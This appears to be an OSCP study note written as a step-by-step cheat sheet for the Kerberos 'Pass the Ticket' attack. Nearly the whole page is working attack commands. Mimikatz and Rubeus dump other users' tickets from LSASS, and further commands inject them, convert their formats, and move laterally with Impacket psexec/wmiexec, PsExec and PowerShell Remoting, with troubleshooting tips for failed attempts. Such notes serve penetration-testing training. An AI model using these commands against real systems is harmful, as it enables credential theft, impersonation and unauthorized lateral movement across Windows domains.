# Pass The Ticket

## When

You have a valid **Kerberos ticket** — a TGT or a TGS — and want to use it to access a resource, without knowing the password or the hash.

## Goal

Inject the ticket into your session and use it for authentication.

## How it works

```text
TGT   → ask the KDC for any service ticket the user can access
TGS   → access to one specific service, no KDC contact
```

> A TGT is more valuable: it lets you reach anything the user can reach. A TGS only opens the service it was issued for.

### Privileges needed

```text
Ticket of another user   → local admin (read it from LSASS)
Ticket of your own user  → no admin needed
```

> Injecting a ticket does not require admin. Reading someone else's ticket from LSASS does.

## From Windows (Mimikatz)

```powershell
.\mimikatz.exe
privilege::debug
sekurlsa::tickets /export
```

> Exports every ticket in memory as `.kirbi` files in the current directory. The filename contains the user and the service.

```text
kerberos::purge
kerberos::ptt <ticket.kirbi>
klist
```

> `purge` clears your current tickets, `ptt` injects the `.kirbi`, `klist` confirms it. Look for the service name and the user in the output.

## From Windows (Rubeus)

```powershell
.\Rubeus.exe dump /nowrap
```

> Lists the tickets in memory as base64. `/nowrap` keeps each one on a single line, so it survives copy-paste.

```powershell
.\Rubeus.exe ptt /ticket:<base64>
.\Rubeus.exe ptt /ticket:<ticket.kirbi>
```

> `ptt` accepts both base64 and a `.kirbi` file.

## From Kali (Impacket)

```shell
impacket-ticketConverter <ticket.kirbi> <ticket.ccache>
export KRB5CCNAME=<ticket.ccache>
```

> Converts a `.kirbi` to the ccache format Impacket uses. The export is mandatory: `-k` reads the ticket from `KRB5CCNAME`.

```shell
impacket-psexec -k -no-pass <domain>/<user>@<host>.<domain>
impacket-wmiexec -k -no-pass <domain>/<user>@<host>.<domain>
```

> Use the **hostname**, not the IP: with an IP, Impacket falls back to NTLM and the ticket is ignored. Add the host to `/etc/hosts`.

## Convert formats

```powershell
# .kirbi → base64
[Convert]::ToBase64String([IO.File]::ReadAllBytes("<ticket.kirbi>"))
```

```powershell
# base64 → .kirbi
[IO.File]::WriteAllBytes("<ticket.kirbi>", [Convert]::FromBase64String("<base64>"))
```

```shell
# .kirbi ↔ .ccache
impacket-ticketConverter <ticket.kirbi> <ticket.ccache>
impacket-ticketConverter <ticket.ccache> <ticket.kirbi>
```

> `ticketConverter` works in both directions.

## Lateral movement

### PowerShell Remoting

```powershell
Enter-PSSession -ComputerName <host>
```

> Works after `kerberos::ptt` in the same session. The ticket must be a TGT, or a TGS for `HOST`/`cifs` on that machine.

### Sacrificial process (Rubeus)

```powershell
.\Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```

> Opens a new logon session with a blank credential and a cmd window in it. Inject the ticket there, then use PowerShell Remoting from that window: your own session stays clean.

### PsExec

```powershell
.\PsExec.exe \\<host>.<domain> cmd
```

> Use the **hostname**: with an IP, Windows uses NTLM and the ticket is ignored.

## Common mistakes

```text
Ticket ignored                    → connected by IP instead of hostname
klist shows the ticket but access denied → TGS for the wrong service
ptt fails                         → wrong format: base64 vs .kirbi
-k -no-pass fails                 → KRB5CCNAME not exported
Ticket expired                    → Kerberos tickets last 10 hours by default
```

## Next

| Finding | Go to |
| --- | --- |
| TGT injected | access any host the user can reach |
| Need a TGT from a hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/OverPass the Hash\|OverPass the Hash]] |
| Have `krbtgt` | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |
| Have a service hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Silver Ticket\|Silver Ticket]] |
| Need the ticket first | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[Rubeus|Rubeus]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/OverPass the Hash|OverPass the Hash]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
